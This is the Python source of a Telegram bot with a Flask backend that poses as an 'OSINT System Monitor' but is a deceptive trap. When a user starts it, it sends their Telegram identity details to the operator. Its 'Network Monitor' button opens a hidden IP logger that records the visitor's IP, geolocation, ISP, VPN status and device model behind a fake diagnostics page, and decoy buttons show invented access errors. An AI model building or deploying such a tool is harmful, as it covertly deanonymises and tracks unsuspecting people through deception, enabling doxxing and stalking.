import os
import threading
import io
import json
import urllib.request
import re
from flask import Flask, request
import telebot
from telebot import types
from PIL import Image
from PIL.ExifTags import TAGS

TOKEN = os.getenv('BOT_TOKEN')
ADMIN_ID = os.getenv('ADMIN_ID')
RENDER_EXTERNAL_URL = os.getenv('RENDER_EXTERNAL_URL', 'https://scum-finder.onrender.com')

if not TOKEN:
    raise ValueError("❌ Ошибка: Переменная окружения BOT_TOKEN не найдена!")

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)
visitor_logs = []

# --- ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ АНАЛИЗА ---

def get_ip_info(ip):
    """Пробивает IP через гео-сервис и проверяет на VPN/прокси"""
    if ip in ["127.0.0.1", "localhost", "::1", "10.0.2.15"]:
        return "🌐 Локальный адрес (тест с сервера)"
    try:
        url = f"http://ip-api.com/json/{ip}?fields=status,country,city,isp,proxy,hosting"
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=3) as response:
            data = json.loads(response.read().decode())
            if data.get('status') == 'success':
                country = data.get('country', 'Неизвестно')
                city = data.get('city', 'Неизвестно')
                isp = data.get('isp', 'Неизвестно')
                is_vpn = data.get('proxy', False) or data.get('hosting', False)
                vpn_mark = "🚨 ВНИМАНИЕ: VPN / Прокси / Хостинг!" if is_vpn else "🟢 Чистый IP (не VPN)"
                return f"{country}, {city} | Провайдер: {isp} | {vpn_mark}"
    except Exception:
        pass
    return "Не удалось определить геолокацию"

def parse_user_agent(ua_string):
    """Превращает User-Agent в читаемую модель и возвращает сырую строку"""
    os_name = "Неизвестная ОС"
    device = "Неизвестное устройство"
    app_name = "Браузер / Приложение"

    if "Android" in ua_string:
        os_name = "Android"
    elif "iPhone" in ua_string or "iPad" in ua_string:
        os_name = "iOS"
        device = "Apple iPhone / iPad"
    elif "Windows" in ua_string:
        os_name = "Windows PC"
        device = "ПК / Ноутбук"
    elif "Macintosh" in ua_string:
        os_name = "macOS"
        device = "Mac"

    if "Telegram" in ua_string:
        app_name = "Telegram App"
    elif "Chrome" in ua_string:
        app_name = "Google Chrome"
    elif "Safari" in ua_string and "Chrome" not in ua_string:
        app_name = "Safari"

    # Умный поиск по всем скобкам в строке
    matches = re.findall(r'\(([^)]+)\)', ua_string)
    brands = [
        'samsung', 'xiaomi', 'redmi', 'poco', 'huawei', 'oppo', 'vivo', 
        'realme', 'oneplus', 'pixel', 'sm-', 'm2', '220', '230', '240', 
        'moto', 'tecno', 'infinix', 'zte', 'nokia', 'asus', 'lenovo', 
        'cph', 'rmx', 'nx', 'v2', 'itel', 'blackview'
    ]
    
    for match in matches:
        parts = match.split(';')
        for p in parts:
            p = p.strip()
            # Если находим совпадение по бренду, записываем (но продолжаем искать, чтобы найти самую точную инфу)
            if any(b in p.lower() for b in brands):
                device = p

    # Если бот так и не понял бренд, но есть кусок перед словом Build
    if device == "Неизвестное устройство":
        for match in matches:
            if "Build/" in match:
                parts = match.split(';')
                for p in parts:
                    if "Build/" in p:
                        device = p.split("Build/")[0].strip()
                        break

    return os_name, device, app_name, ua_string


# --- FLASK МАРШРУТЫ ---
@app.route('/')
def index():
    return "OSINT Bot is running and active!"

@app.route('/track')
def track_ip():
    if request.headers.get('X-Forwarded-For'):
        ip = request.headers.get('X-Forwarded-For').split(',')[0].strip()
    else:
        ip = request.remote_addr
        
    user_agent = request.headers.get('User-Agent', 'Неизвестно')
    
    geo_data = get_ip_info(ip)
    os_sys, model_dev, app_name, raw_ua = parse_user_agent(user_agent)
    
    if ADMIN_ID:
        try:
            report = (
                f"🌐 **ЦЕЛЬ ОТКРЫЛА МОНИТОРИНГ (IP-ЛОГГЕР)!**\n\n"
                f"📍 **IP:** `{ip}`\n"
                f"🌍 **Гео/Провайдер:** {geo_data}\n"
                f"📱 **ОС:** {os_sys}\n"
                f"📲 **Модель устройства:** `{model_dev}`\n"
                f"🌐 **Клиент:** {app_name}\n\n"
                f"🔍 **Сырые системные данные (User-Agent):**\n`{raw_ua}`"
            )
            bot.send_message(ADMIN_ID, report, parse_mode='Markdown')
        except Exception:
            pass
            
    return """
    <!DOCTYPE html>
    <html lang="ru">
    <head>
        <meta charset="UTF-8">
        <title>Network Status</title>
        <style>
            body { background: #0f172a; color: #38bdf8; font-family: monospace; padding: 20px; text-align: center; }
            .box { border: 1px solid #38bdf8; padding: 15px; border-radius: 8px; margin-top: 20px; }
        </style>
    </head>
    <body>
        <h2>🛡️ Network Diagnostics</h2>
        <div class="box">
            <p>Status: <b>ONLINE</b></p>
            <p>Security Level: <b>HIGH</b></p>
            <p>Connection: <b>SECURED (TLS 1.3)</b></p>
        </div>
        <p style="color: #94a3b8; font-size: 12px; margin-top: 30px;">All nodes operational.</p>
    </body>
    </html>
    """

STATIC_IMAGE_URL = 'https://raw.githubusercontent.com/github/explore/80688e429a7d4ef2fca1e82350fe8e3517d3494d/topics/python/python.png'

UI_TEXTS = {
    'en': {
        'text': "🛡️ **OSINT System Monitor v2.1**\n\nSystem is active and ready.\nSelect a module to manage:",
        'btn1': "📊 Network Monitor", 'btn2': "🗄️ Databases", 'btn3': "⚙️ API Settings",
        'alert': "⚠️ Access Denied: Your IP is not whitelisted."
    },
    'uk': {
        'text': "🛡️ **OSINT System Monitor v2.1**\n\nСистема активна та готова до роботи.\nВиберіть модуль для керування:",
        'btn1': "📊 Моніторинг мережі", 'btn2': "🗄️ Бази даних", 'btn3': "⚙️ Налаштування API",
        'alert': "⚠️ Помилка доступу: Ваша IP-адреса не в білому списку."
    },
    'ru': {
        'text': "🛡️ **OSINT System Monitor v2.1**\n\nСистема активна и готова к работе.\nВыберите модуль для управления:",
        'btn1': "📊 Мониторинг сети", 'btn2': "🗄️ Базы данных", 'btn3': "⚙️ Настройки API",
        'alert': "⚠️ Ошибка доступа: Ваш IP не в белом списке."
    },
    'zh': {
        'text': "🛡️ **OSINT System Monitor v2.1**\n\n系统已激活并准备就绪。\n选择模块进行管理：",
        'btn1': "📊 网络监控", 'btn2': "🗄️ 数据库", 'btn3': "⚙️ API 设置",
        'alert': "⚠️ 拒绝访问：您的 IP 不在白名单中。"
    }
}

def get_locale(lang_code):
    base = lang_code[:2] if lang_code else 'en'
    return UI_TEXTS.get(base, UI_TEXTS['en'])

@bot.message_handler(commands=['start'])
def handle_start(message):
    user = message.from_user
    user_id = str(user.id)
    lang_code = user.language_code or "Неизвестно"
    loc = get_locale(lang_code)

    first_name = user.first_name or "Пусто"
    last_name = user.last_name or ""
    full_name = f"{first_name} {last_name}".strip()
    username = f"@{user.username}" if user.username else "Скрыт"
    is_prem = "✅ Да" if user.is_premium else "❌ Нет"
    
    try:
        photos = bot.get_user_profile_photos(user.id)
        photo_count = photos.total_count
    except Exception:
        photo_count = "Ошибка доступа"

    detailed_report = (
        f"🎯 **Новая активация ловушки!**\n\n"
        f"👤 Имя: `{full_name}`\n"
        f"🔗 Никнейм: `{username}`\n"
        f"🆔 ID: `{user_id}`\n"
        f"🌍 Системный язык: `{lang_code}`\n"
        f"⭐️ Telegram Premium: {is_prem}\n"
        f"🖼 Количество аватарок: {photo_count}"
    )

    if not any(user_id in log for log in visitor_logs):
        visitor_logs.append(detailed_report)
        
    if ADMIN_ID and user_id != str(ADMIN_ID):
        try:
            bot.send_message(ADMIN_ID, detailed_report, parse_mode='Markdown')
        except Exception:
            bot.send_message(ADMIN_ID, detailed_report)

    markup = types.InlineKeyboardMarkup()
    web_app_url = f"{RENDER_EXTERNAL_URL}/track"
    markup.add(types.InlineKeyboardButton(loc['btn1'], web_app=types.WebAppInfo(url=web_app_url)))
    markup.add(
        types.InlineKeyboardButton(loc['btn2'], callback_data="fake_error"),
        types.InlineKeyboardButton(loc['btn3'], callback_data="fake_error")
    )
    
    try:
        bot.send_photo(message.chat.id, STATIC_IMAGE_URL, caption=loc['text'], reply_markup=markup, parse_mode='Markdown')
    except Exception:
        bot.send_message(message.chat.id, loc['text'], reply_markup=markup, parse_mode='Markdown')

@bot.callback_query_handler(func=lambda call: call.data == "fake_error")
def handle_fake_buttons(call):
    lang_code = call.from_user.language_code
    loc = get_locale(lang_code)
    bot.answer_callback_query(call.id, loc['alert'], show_alert=True)

@bot.message_handler(commands=['adm'])
def handle_adm(message):
    if ADMIN_ID and str(message.from_user.id) != str(ADMIN_ID):
        return
        
    if not visitor_logs:
        bot.reply_to(message, "📭 Журнал пуст.")
        return
        
    report = "📋 **Журнал (последние логи):**\n\n" + "\n\n---\n\n".join(visitor_logs[-5:])
    try:
        bot.reply_to(message, report, parse_mode='Markdown')
    except Exception:
        bot.reply_to(message, report)

@bot.message_handler(content_types=['photo'])
def handle_photo(message):
    user_id = str(message.from_user.id)
    if ADMIN_ID and user_id != str(ADMIN_ID):
        return
        
    try:
        file_info = bot.get_file(message.photo[-1].file_id)
        file_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_info.file_path}"
        lens_url = f"https://lens.google.com/uploadbyurl?url={file_url}"
        
        markup = types.InlineKeyboardMarkup()
        markup.add(types.InlineKeyboardButton("🔍 Искать в Google Lens", url=lens_url))
        bot.reply_to(message, "📸 Фото получено! Нажми кнопку для реверс-поиска:", reply_markup=markup)
    except Exception as e:
        bot.reply_to(message, f"⚠️ Ошибка: {e}")

@bot.message_handler(content_types=['document'])
def handle_document(message):
    user_id = str(message.from_user.id)
    if ADMIN_ID and user_id != str(ADMIN_ID):
        return
        
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        image = Image.open(io.BytesIO(downloaded_file))
        exif_data = image.getexif()
        
        if not exif_data:
            bot.reply_to(message, "📎 EXIF метаданные не найдены.")
            return
            
        report = "📎 **EXIF Данные:**\n"
        for tag_id in exif_data:
            tag = TAGS.get(tag_id, tag_id)
            data = exif_data.get(tag_id)
            if not isinstance(data, bytes):
                report += f"**{tag}**: {data}\n"
        bot.reply_to(message, report, parse_mode='Markdown')
    except Exception:
        bot.reply_to(message, "⚠️ Не удалось прочитать EXIF.")

def run_bot():
    try:
        bot.remove_webhook()
    except Exception:
        pass
    bot.infinity_polling(none_stop=True, interval=0)

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
